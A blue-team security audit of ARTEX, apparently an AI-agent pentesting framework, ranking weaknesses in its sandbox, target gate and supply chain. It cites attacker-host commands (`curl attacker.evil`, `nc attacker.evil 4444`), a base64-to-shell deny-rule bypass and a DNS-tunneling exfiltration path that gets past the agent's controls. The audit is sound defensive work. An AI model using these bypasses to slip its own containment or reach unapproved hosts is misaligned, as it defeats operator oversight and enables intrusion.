# ARTEX Security Audit — Consolidated Blue-Team Report

**Target:** ARTEX, BaaRai fork, commit `c985c830` (pulled to Kali + Parrot 2026-12-02)
**Upstream:** `github.com/Autumn-27/artex` (still the `go.mod` module path) — original repo pulled from GitHub for abuse; all forks treated as hostile.
**Method:** read-only static review of an isolated copy (`scp` out of the Kali VM, sha256-verified). Nothing executed, built, or installed. Five parallel reviewers (on-host scripts/containers, guard/intercept, sandbox/egress, server auth/SSRF, supply-chain/phone-home); critical findings spot-verified against source by hand.
**Companion file:** `artex-supply-chain-audit.md` (the supply-chain reviewer's standalone detail).

---

## Verdict

**Safe to run in the lab as planned — provided the default sandbox stays on, the API binds to localhost, it is built and run inside the VM, and the VM + host firewall remains the real containment boundary.**

No backdoor, no phone-home, no hardcoded exfil endpoints, no auth bypass. The code is more hardened than most commercial tools. Its one genuine weakness is that *its own* application-level "don't attack the wrong host" leash is off-by-default and Bash-blind — which is exactly why the VM / firewalld / isolated-net design is the thing that actually provides containment.

---

## The integrated conclusion (what each layer only half-shows)

- ARTEX's **app-layer target gate** (its network leash) is **off by default** and, even when on, **does not constrain Bash subprocess connections** — `curl attacker.evil`, `nc attacker.evil 4444`, or a runtime-built target walk straight past it. (Verified in source: `db/schema.sql:567`, `guard/guard.go:201-209`, `intercept/target_extract.go:59-69`.)
- **But** in the default `ARTEX_SANDBOX=required` mode, the Bash tool runs inside a per-task worker on a Docker `Internal: true` network with **no internet route** except a **deny-by-default egress proxy** — so an arbitrary TCP connection is blocked at the network layer even though the app gate ignored it. Fail-closed and well built.
- **Therefore:** containment comes from **sandbox network isolation + the VM/firewall**, not from ARTEX's command-parsing brakes. Set `ARTEX_SANDBOX=off` and all of that network containment disappears, leaving only the VM + firewalld — which is why that boundary was built.

---

## Findings, ranked by real risk to this lab

| # | Severity | Finding | Where |
|---|----------|---------|-------|
| 1 | HIGH (host-only) | `install.sh` pipes `curl https://get.docker.com \| sh` as root and adds the user to the `docker` group (persistent host root). Only triggers if run **on the Fedora host** with Docker absent; the Kali branch does not hit it. | `install.sh:142`, `:111` |
| 2 | HIGH | Target gate is `DEFAULT false` for chat + unscoped tasks; unmatched calls **default to allow** ("when it is off or unwired… allow"); LLM judge ships disabled. ARTEX's own brakes are effectively off out of the box. (verified) | `db/schema.sql:567`, `guard/guard.go:201-209` |
| 3 | MEDIUM | **DNS tunneling works even with egress enforcement on** — DNS is forwarded regardless of the allowlist. Low-bandwidth C2/exfil path that survives the sandbox. | `egress-guard` (documented) |
| 4 | MEDIUM | Docker image `CMD` and `dev.sh` bind `:8787`/`:8788` = 0.0.0.0. Native binary + both shipped composes use `127.0.0.1`, but `--network host`, `ARTEX_BIND_ADDR=0.0.0.0`, or a raw `-addr :8787` exposes the API **and the MITM proxy** to all of ai-net. | `Dockerfile:324`, `dev.sh:18` |
| 5 | MEDIUM | SSRF guards deliberately **allow RFC1918**, so a notify webhook / MCP endpoint can be aimed at the host `10.20.20.1` or any ai-net service. Cloud metadata (169.254.169.254) is blocked everywhere; requires an authed admin to configure. | `mcphttp/ssrf.go`, `notify/http.go` |
| 6 | MEDIUM | `ARTEX_SANDBOX=off` removes **all** OS-level network containment — one env var flips fail-closed to wide-open. | `server/sandbox.go:50-57` |
| 7 | LOW/MED | `docker-compose.ghcr.yml` runs **opaque mutable-tag prebuilt images** from the fork's own registry (not the audited source). Three sandbox images also use mutable `debian:bookworm-slim`. | `docker-compose.ghcr.yml`, `Dockerfile.runner/.worker/.egress-proxy` |
| 8 | LOW | Built-in deny rules are **base64-bypassable regexes** (`echo <b64>\|base64 -d\|sh`), scoped to destructive-local commands; the one data-exfil rule **ships disabled**. | `db/db.go:452-695` |
| 9 | LOW | Chat bridge (if enabled) is a **second control plane** — anyone in the allowlisted Telegram chat can approve tool execution and read findings **without the console password**. Opt-in, outbound long-poll (not an inbound listener). | `server/chatbridge_approvals.go:174` |
| 10 | LOW | `.env` (POSTGRES_PASSWORD, runner token, API keys) created at default umask (likely world-readable); `config.json` is correctly `chmod 600`. Minor on a single-user VM. | `install.sh:279` |

---

## What is genuinely strong (where not to spend effort)

- **No malice.** No hardcoded secrets, no exfil endpoints, no telemetry. Only fixed runtime outbound is an **opt-in** GitHub version check with no identifiers (`server/update_check.go:18`).
- **Container hardening is excellent:** workers run uid 10001, `cap_drop: ALL`, `no-new-privileges`, read-only rootfs, setuid stripped, mem/pid/cpu limits; `docker.sock` isolated behind a bearer token on an `internal: true` network; build downloads sha256/digest/commit-pinned; `npm ci --ignore-scripts`, pip `--require-hashes`.
- **Auth is solid:** JWT HS256 with explicit method pinning (no alg-confusion), bearer-only (no CSRF), constant-time token compares, login rate-limiting, strong path-traversal defenses, auth enforced on every `/api` route except login/health.
- **Agent cannot disable/exempt its own rules or self-authorize egress** — rule CRUD is operator-only HTTP endpoints, not agent tools. Prompt-injection cannot unlock the gate.
- **Address-pinning / IDN / decimal-IP / DNS-rebinding / redirect defenses are correctly built** — but cover only WebFetch / the HTTP tool, not Bash.

---

## Go / no-go configuration (how to run it safely here)

1. **Build and run everything inside the Kali VM.** Never run `install.sh` on the Fedora host (finding 1).
2. **Keep `ARTEX_SANDBOX=required`** (default). This is the fail-closed network containment. Do not set `off`.
3. **Pin the bind address** — launch with `-addr 127.0.0.1:8787` / `ARTEX_BIND_ADDR=127.0.0.1`; do **not** use `--network host` or `dev.sh` (finding 4).
4. **Build from source** via the local composes — not `docker-compose.ghcr.yml`; skip the `bench` and `egress` overlays (findings 4, 7).
5. **Create tasks scoped** (company/intercept rules) so the target gate defaults on, pinned to lab subnets — belt-and-suspenders over the sandbox.
6. **Let the host firewall own DNS.** DNS tunneling (finding 3) is the one exfil path that survives the sandbox; firewalld/OPNsense rules restricting + logging Kali's DNS egress close it — ARTEX will not.

**Bottom line:** the VM + firewalld + isolated ai-net is the real boundary. This audit confirms ARTEX does nothing hostile behind your back, but also does not reliably contain its own abliterated model — so do not lean on its brakes.
